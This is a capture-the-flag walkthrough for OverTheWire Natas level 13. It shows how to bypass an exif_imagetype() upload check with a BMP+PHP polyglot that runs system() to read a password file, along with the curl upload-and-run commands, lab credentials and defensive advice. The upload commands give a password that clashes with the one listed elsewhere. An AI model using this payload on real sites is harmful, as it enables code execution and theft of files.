---
title: "OverTheWire Natas — Level 12 → 13"
description: "A step by step tutorial for OverTheWire Natas Level 12 → 13."
pubDate: "2024-03-04"
slug: "overTheWire-Natas-Level-12-to-13"
category: "Web"
series: "natas"
seriesOrder: 13
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "file-upload", "polyglot"]
officialUrl: "https://overthewire.org/wargames/natas/natas13.html"
comments: true
readingTime: 5
---

## Login

URL: <http://natas13.natas.labs.overthewire.org>  
Credentials: **natas13:trbs5pCjCrkuSknBBKHhaBxq6Wm1j3LC**

```bash
# Using curl (optional):
curl -u natas13:trbs5pCjCrkuSknBBKHhaBxq6Wm1j3LC http://natas13.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-12-to-13/homepage.jpg)

## Task

This level is another **file upload** challenge building directly on Level 12, except now the server verifies that the uploaded file is an **image** using PHP's `exif_imagetype()`.

## A little bit of Theory

From the source:

```php
if (array_key_exists("filename", $_POST)) {
  $target_path = makeRandomPathFromFilename("upload", $_POST["filename"]);

  $err = $_FILES['uploadedfile']['error'];
  if ($err) {
    if ($err === 2) echo "The uploaded file exceeds MAX_FILE_SIZE";
    else echo "Something went wrong :/";
  } else if (filesize($_FILES['uploadedfile']['tmp_name']) > 1000) {
    echo "File is too big";
  } else if (! exif_imagetype($_FILES['uploadedfile']['tmp_name'])) {
    echo "File is not an image";
  } else {
    if (move_uploaded_file($_FILES['uploadedfile']['tmp_name'], $target_path)) {
      echo "The file <a href=\"$target_path\">$target_path</a> has been uploaded";
    }
  }
}
```

### How two parsers read the same file differently

This bypass works because **two different components** inspect the exact same file with completely different assumptions:

```
Byte offset:   0x00 0x01   0x02 0x03 0x04 0x05 0x06 ...
File content:   B    M      <    ?    p    h    p  ...   ?>
                └────┬───┘  └──────────────┬──────────────┘
                     │                     │
  1) Upload time:    ▼                     │
     exif_imagetype() reads leading bytes  │
     "BM" == IMAGETYPE_BMP (truthy!) ──▶ PASSES check
                                           │
  2) Request time (saved as .php):         ▼
     Zend PHP engine treats leading "BM" as raw HTML text,
     then executes everything inside <?php ... ?>!
```

* **Upload validation (`exif_imagetype`):** Under the hood, PHP's `php_getimagetype()` only reads the **first few magic bytes** at offset `0` of `tmp_name` (`FF D8 FF` for JPEG, `\x89PNG` for PNG, `GIF87a`/`GIF89a` for GIF, `BM` for BMP) and returns an integer constant (`IMAGETYPE_BMP = 6`, `IMAGETYPE_GIF = 1`, etc.). Crucially, unlike `getimagesize()`—which actually tries to parse container headers for width and height—`exif_imagetype()` never checks image dimensions, header checksums, or pixel data.
* **Execution (`mod_php`):** The stored extension is still controlled by the hidden **`filename`** field (`$_POST["filename"]`), just like Level 12. Once saved as `upload/<random>.php`, Apache hands the file to PHP's Zend lexer. Because Zend starts in HTML output mode (`INITIAL` state) until it encounters `<?php`, it echoes the leading `BM` bytes straight into the HTTP response body and executes everything inside `<?php ... ?>` immediately afterward.

**BMP magic bytes** are simply `BM` (`0x42 0x4D`)—two plain ASCII letters, making it the cleanest header to prepend without touching binary hex editors or worrying about `printf` escaping `\x89`. Another practical reason `BM` and `GIF89a` beat embedding PHP inside a full binary JPEG or PNG: if `short_open_tag` is enabled in `php.ini`, any accidental `0x3C 0x3F` (`<?`) byte pair inside compressed pixel data triggers a fatal parse error before your `<?php` block even runs. With a bare 2-byte `BM` prefix, there is zero binary noise to collide with the PHP lexer. (And if a stricter target used `getimagesize()` instead of `exif_imagetype()`, `GIF89a` followed by 4 minimal width/height bytes like `\x01\x00\x01\x00` works similarly as a valid tiny GIF + PHP polyglot.)

## Solution (no Burp, curl-only)

1. **Create a tiny BMP+PHP “polyglot”**

   Prepend `BM` (no leading space or newline!) to valid PHP that prints the next password:

   ```php
   BM<?php
   echo system("cat /etc/natas_webpass/natas14");
   ?>
   ```

   Save as `shell13.php`.
   Keep it under **1000 bytes**.

2. **Upload with curl (force `.php` extension)**

   ```bash
   curl -s -L -u natas13:jmLTY0qiPZBbaKc9341cqPQZBJv7MQbY \
     -F "MAX_FILE_SIZE=1000" \
     -F "filename=shell.php" \
     -F "uploadedfile=@shell13.php" \
     http://natas13.natas.labs.overthewire.org/index.php
   ```

   The server responds with a link such as:

   ```
   The file <a href="upload/98myk053xn.php">upload/98myk053xn.php</a> has been uploaded
   ```

3. **Execute the uploaded script**

   ```bash
   curl -s -L -u natas13:jmLTY0qiPZBbaKc9341cqPQZBJv7MQbY \
     "http://natas13.natas.labs.overthewire.org/upload/98myk053xn.php"
   ```

   The output contains the next level’s password (you will see `BM` right at the start of the output because PHP echoes bytes outside `<?php ... ?>` verbatim—just ignore those two characters).

### Alternative: one-line generation & `GIF89a`

If you don't want to create `shell13.php` manually in an editor (or want to avoid accidental UTF-8 BOM bytes), `printf` writes exact leading bytes directly:

```bash
printf 'BM<?php system("cat /etc/natas_webpass/natas14"); ?>' > shell13.php
```

And if a stricter target rejects BMP (`IMAGETYPE_BMP`) in favor of GIF, `GIF89a<?php ... ?>` works identically because `GIF89a` is also pure ASCII and passes `exif_imagetype()` as `IMAGETYPE_GIF`.

## Password

```
z3UYcr4v4uBpeX8f7EZbMHlzK4UR2XtQ
```

## Troubleshooting

* **“File is not an image”** → Make sure the file **starts at byte 0 with** `BM` (no newline, space, or UTF-8 BOM before it). Verify with `head -c 6 shell13.php | xxd` or `file shell13.php`.
* **Saved with `.jpg`** → You forgot to override the hidden `filename` field to a `.php` extension in your form data (`-F "filename=shell.php"`).
* **Getting `401 Unauthorized` from `curl`?** → Double-check that the `-u natas13:...` password matches your active Level 12 output (`trbs5pCjCrkuSknBBKHhaBxq6Wm1j3LC`).
* **File too big** → Keep the payload under 1000 bytes (our 59-byte polyglot has plenty of headroom).
* **404 on upload path** → Use the **exact** random path returned by the server for that upload.

## Real-world takeaway

Magic-byte inspection (`exif_imagetype()`, `finfo_file()`, Python `imghdr`) is a weak security boundary on its own because it checks *prefixes* (or naive container signatures), not full structural validity—meaning polyglot files (`GIF89a` + PHP, JPEG EXIF comment blocks + PHP, or PNG `tEXt` chunks + JavaScript) slip right through and remain valid images to one parser while acting as code to another.

In real applications, user-uploaded images should be **decoded and re-encoded** through a hardened imaging library (`GD`, `ImageMagick` with a restricted `policy.xml`, or `libvips`) into a fresh raster buffer, which strips all metadata, comments, and trailing code. Even after re-encoding, always enforce a server-side extension allowlist, store uploads outside the executable webroot, and serve them from a sandboxed origin with `X-Content-Type-Options: nosniff`.

---

**Great job 🎉** You bypassed `exif_imagetype()` by crafting a BMP+PHP polyglot and executed your own code to exfiltrate the next password. On to **natas14**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
